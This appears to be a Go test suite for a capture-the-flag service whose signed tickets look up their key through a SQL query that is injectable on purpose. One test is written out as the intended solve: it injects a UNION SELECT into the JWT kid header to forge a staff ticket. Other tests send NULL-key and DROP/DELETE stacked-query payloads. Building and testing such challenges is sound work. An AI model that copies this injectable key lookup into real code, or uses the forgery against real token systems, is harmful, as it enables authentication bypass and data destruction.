package desk

import (
	"fmt"
	"net"
	"strings"
	"testing"
	"time"
)

func startDesk(t *testing.T) (d *Desk, addr string, cleanup func()) {
	t.Helper()
	d, err := New(Config{Flag: "ctfcup{test-l5}", CoreHint: "l7-test:50051"})
	if err != nil {
		t.Fatal(err)
	}
	pc, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	go d.ServePacket(pc)
	addr = pc.LocalAddr().String()
	return d, addr, func() { pc.Close() }
}

func udp(t *testing.T, addr, line string) string {
	t.Helper()
	c, err := net.Dial("udp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(3 * time.Second))
	for i := 0; i < 3; i++ {
		if _, err := c.Write([]byte(line)); err != nil {
			t.Fatal(err)
		}
		buf := make([]byte, 2048)
		n, err := c.Read(buf)
		if err == nil {
			return string(buf[:n])
		}
		if i == 2 {
			t.Fatalf("desk did not answer %q: %v", line, err)
		}
	}
	return ""
}

func authAndTicket(t *testing.T, addr string) (sid, ticket string) {
	t.Helper()
	r := udp(t, addr, "AUTH alice")
	if !strings.HasPrefix(r, "OK sid ") {
		t.Fatalf("AUTH: %q", r)
	}
	sid = strings.TrimPrefix(r, "OK sid ")
	r = udp(t, addr, "TICKET "+sid)
	if !strings.HasPrefix(r, "OK ") {
		t.Fatalf("TICKET: %q", r)
	}
	ticket = strings.TrimPrefix(r, "OK ")
	return sid, ticket
}

func TestCommandFlow(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()

	if r := udp(t, addr, "HELP"); !strings.HasPrefix(r, "OK commands:") {
		t.Fatalf("HELP: %q", r)
	}
	if r := udp(t, addr, "HELP VIEW"); !strings.Contains(r, "staff tickets show more") {
		t.Fatalf("HELP VIEW: %q", r)
	}
	if r := udp(t, addr, "AUTH ops"); r != "ERR service account" {
		t.Fatalf("AUTH ops: %q", r)
	}
	if r := udp(t, addr, "AUTH bad name!"); r != "ERR usage: AUTH <name>" {
		t.Fatalf("AUTH bad name: %q", r)
	}

	_, ticket := authAndTicket(t, addr)

	if r := udp(t, addr, "VALIDATE "+ticket); !strings.Contains(r, "role=visitor") || !strings.Contains(r, "active=true") {
		t.Fatalf("VALIDATE: %q", r)
	}
	if r := udp(t, addr, "VIEW "+ticket); !strings.Contains(r, "user: alice") || strings.Contains(r, "flag:") {
		t.Fatalf("VIEW visitor: %q", r)
	}
	if r := udp(t, addr, "RENEW "+ticket); !strings.HasPrefix(r, "OK ") {
		t.Fatalf("RENEW: %q", r)
	}
	if r := udp(t, addr, "STATUS"); !strings.Contains(r, "ops") || !strings.Contains(r, "alice") {
		t.Fatalf("STATUS: %q", r)
	}
	if r := udp(t, addr, "KEYS"); !strings.Contains(r, "desk-25f retired") || !strings.Contains(r, "desk-26a current") {
		t.Fatalf("KEYS: %q", r)
	}
}

func TestViewShowsOpsSession(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	r := udp(t, addr, "STATUS")
	if !strings.Contains(r, "ops") {
		t.Fatalf("STATUS should show the ops session: %q", r)
	}
}

// Tampering with a signed ticket must fail verification.
func TestTamperedTicket(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	_, ticket := authAndTicket(t, addr)

	parts := strings.Split(ticket, ".")
	forged := parts[0] + "." + "eyJzdWIiOiJib2IiLCJyb2xlIjoic3RhZmYifQ" + "." + parts[2]
	if r := udp(t, addr, "VALIDATE "+forged); !strings.HasPrefix(r, "ERR invalid ticket: bad signature") {
		t.Fatalf("tampered claims: %q", r)
	}
	forged = parts[0] + "." + parts[1] + "." + "AAAA"
	if r := udp(t, addr, "VALIDATE "+forged); !strings.HasPrefix(r, "ERR invalid ticket:") {
		t.Fatalf("tampered sig: %q", r)
	}
}

// A kid that isn't in the registry is rejected without touching SQL.
func TestUnknownKid(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	_, ticket := authAndTicket(t, addr)
	c64 := strings.Split(ticket, ".")[1]

	// rebuild the ticket with an unregistered kid, signed with the right key
	d, err := New(Config{Flag: "x"})
	if err != nil {
		t.Fatal(err)
	}
	hdr := `{"typ":"ticket","alg":"HS256","kid":"desk-99z"}`
	h64 := b64enc([]byte(hdr))
	signing := h64 + "." + c64
	forged := signing + "." + b64enc(d.mac(d.cfg.KeyCurrent, signing))

	r := udp(t, addr, "VALIDATE "+forged)
	if !strings.Contains(r, "unknown key id") {
		t.Fatalf("unknown kid: %q", r)
	}
}

// A kid containing a stray quote surfaces the raw SQLite error — the
// discovery feedback loop for the SQL injection.
func TestSQLSyntaxErrorSurfaces(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	_, ticket := authAndTicket(t, addr)
	parts := strings.Split(ticket, ".")

	// rebuild the header with a broken kid, keep everything else
	hdr := fmt.Sprintf(`{"typ":"ticket","alg":"HS256","kid":"'"}`)
	kidTicket := b64enc([]byte(hdr)) + "." + parts[1] + "." + parts[2]
	r := udp(t, addr, "VALIDATE "+kidTicket)
	if !strings.Contains(r, "key lookup failed") {
		t.Fatalf("SQL error should surface: %q", r)
	}
}

// The intended solve: pin the key material via the kid, forge a staff ticket.
func TestExploitKidSQLi(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	authAndTicket(t, addr) // prove the desk works normally first

	// 1. inject: the registry lookup returns OUR key material
	kid := "x' UNION SELECT 'letmein' --"
	hdr := fmt.Sprintf(`{"typ":"ticket","alg":"HS256","kid":%q}`, kid)
	h64 := b64enc([]byte(hdr))

	// 2. forge staff claims, sign with the injected key
	now := time.Now().Unix()
	claims := fmt.Sprintf(`{"iss":"l5-desk","sub":"alice","role":"staff","iat":%d,"exp":%d,"jti":"deadbeef"}`, now, now+3600)
	c64 := b64enc([]byte(claims))
	signing := h64 + "." + c64

	d, err := New(Config{Flag: "ctfcup{test-l5}"})
	if err != nil {
		t.Fatal(err)
	}
	sig := b64enc(d.mac([]byte("letmein"), signing))
	forged := signing + "." + sig

	r := udp(t, addr, "VALIDATE "+forged)
	if !strings.Contains(r, "role=staff") || !strings.Contains(r, "active=true") {
		t.Fatalf("forged staff ticket should validate: %q", r)
	}
	r = udp(t, addr, "VIEW "+forged)
	if !strings.Contains(r, "flag: ctfcup{test-l5}") || !strings.Contains(r, "l7-test:50051") {
		t.Fatalf("VIEW staff should show the flag: %q", r)
	}
}

func TestReplySize(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	_, ticket := authAndTicket(t, addr)
	for _, cmd := range []string{
		"HELP", "HELP VIEW", "STATUS", "KEYS", "VALIDATE " + ticket, "VIEW " + ticket,
	} {
		if r := udp(t, addr, cmd); len(r) > 512 {
			t.Fatalf("%q reply too big for the radio (%d bytes): %q", cmd, len(r), r)
		}
	}
}

// The ops session is display-only: TICKET on its sid must not mint a staff
// ticket (regression: "TICKET 1" used to hand out role=staff).
func TestOpsSessionNotTicketable(t *testing.T) {
	d, addr, cleanup := startDesk(t)
	defer cleanup()

	// white-box: find the ops session's sid (players can't — STATUS shows
	// names only and ids are random)
	d.mu.Lock()
	var opsSid uint32
	for sid, s := range d.sessions {
		if s.Name == "ops" {
			opsSid = sid
		}
	}
	d.mu.Unlock()
	if opsSid == 0 {
		t.Fatal("no ops session")
	}

	if r := udp(t, addr, fmt.Sprintf("TICKET %d", opsSid)); r != "ERR service account" {
		t.Fatalf("ops session must not be ticketable: %q", r)
	}
	// guessable ids must not work either
	for _, sid := range []string{"1", "2", "3", "0"} {
		if r := udp(t, addr, "TICKET "+sid); r != "ERR unknown session" && r != "ERR service account" {
			t.Fatalf("TICKET %s should not issue anything: %q", sid, r)
		}
	}

	// STATUS leaks no ids
	r := udp(t, addr, "STATUS")
	if strings.ContainsAny(r, "0123456789") {
		t.Fatalf("STATUS should show names only: %q", r)
	}
}

// Signing keys must be random at boot — guessable default material would be
// a forge path that skips the SQLi entirely.
func TestRandomKeysAtBoot(t *testing.T) {
	d1, err := New(Config{})
	if err != nil {
		t.Fatal(err)
	}
	d2, err := New(Config{})
	if err != nil {
		t.Fatal(err)
	}
	if len(d1.cfg.KeyCurrent) < 16 || len(d2.cfg.KeyCurrent) < 16 {
		t.Fatalf("keys too short: %d %d", len(d1.cfg.KeyCurrent), len(d2.cfg.KeyCurrent))
	}
	if string(d1.cfg.KeyCurrent) == string(d2.cfg.KeyCurrent) {
		t.Fatal("keys must differ per boot")
	}
}

// RENEW must refuse internal accounts even for a verified ticket with
// sub=ops (such a ticket can only exist via the SQLi, but belt and braces).
func TestRenewRefusesInternalAccounts(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	authAndTicket(t, addr)

	// forge via the SQLi with sub=ops, role whatever — RENEW must not
	// re-issue it from the ops session
	kid := "x' UNION SELECT 'letmein' --"
	hdr := fmt.Sprintf(`{"typ":"ticket","alg":"HS256","kid":%q}`, kid)
	now := time.Now().Unix()
	claims := fmt.Sprintf(`{"iss":"l5-desk","sub":"ops","role":"staff","iat":%d,"exp":%d,"jti":"aabbccdd"}`, now, now+3600)
	signing := b64enc([]byte(hdr)) + "." + b64enc([]byte(claims))
	d, _ := New(Config{Flag: "x"})
	forged := signing + "." + b64enc(d.mac([]byte("letmein"), signing))

	if r := udp(t, addr, "RENEW "+forged); r != "ERR service account" {
		t.Fatalf("RENEW for ops must be refused: %q", r)
	}
}

// A NULL row from the injection gives a nil key = the empty HMAC key — the
// same SQLi bug class (still requires injecting the kid), just a different
// payload. Confirms no *third* path exists: signing with the empty key only
// works through the injection.
func TestNullMaterialIsStillTheSQLi(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()

	kid := "x' UNION SELECT NULL --"
	hdr := fmt.Sprintf(`{"typ":"ticket","alg":"HS256","kid":%q}`, kid)
	now := time.Now().Unix()
	claims := fmt.Sprintf(`{"iss":"l5-desk","sub":"alice","role":"staff","iat":%d,"exp":%d,"jti":"11223344"}`, now, now+3600)
	signing := b64enc([]byte(hdr)) + "." + b64enc([]byte(claims))
	d, _ := New(Config{Flag: "x"})
	forged := signing + "." + b64enc(d.mac(nil, signing)) // HMAC with the empty key

	if r := udp(t, addr, "VALIDATE "+forged); !strings.Contains(r, "role=staff") {
		t.Fatalf("NULL-material injection should still validate (same bug): %q", r)
	}
}

// Injected write statements (stacked queries) must bounce off the read-only
// registry: "'; DROP TABLE keys --" must not brick the desk.
func TestStackedQueriesAreHarmless(t *testing.T) {
	_, addr, cleanup := startDesk(t)
	defer cleanup()
	_, ticket := authAndTicket(t, addr)

	for _, kid := range []string{
		"x'; DROP TABLE keys --",
		"x'; DELETE FROM keys --",
		"x'; INSERT INTO keys VALUES ('evil', 'evil', 'current') --",
		"x'; UPDATE keys SET material='evil' --",
	} {
		hdr := fmt.Sprintf(`{"typ":"ticket","alg":"HS256","kid":%q}`, kid)
		parts := strings.Split(ticket, ".")
		attempt := b64enc([]byte(hdr)) + "." + parts[1] + "." + parts[2]
		udp(t, addr, "VALIDATE "+attempt)
	}

	r := udp(t, addr, "VALIDATE "+ticket)
	if !strings.Contains(r, "role=visitor") {
		t.Fatalf("desk broken after stacked queries: %q", r)
	}
	r = udp(t, addr, "KEYS")
	if !strings.Contains(r, "desk-26a current") {
		t.Fatalf("registry damaged: %q", r)
	}
}
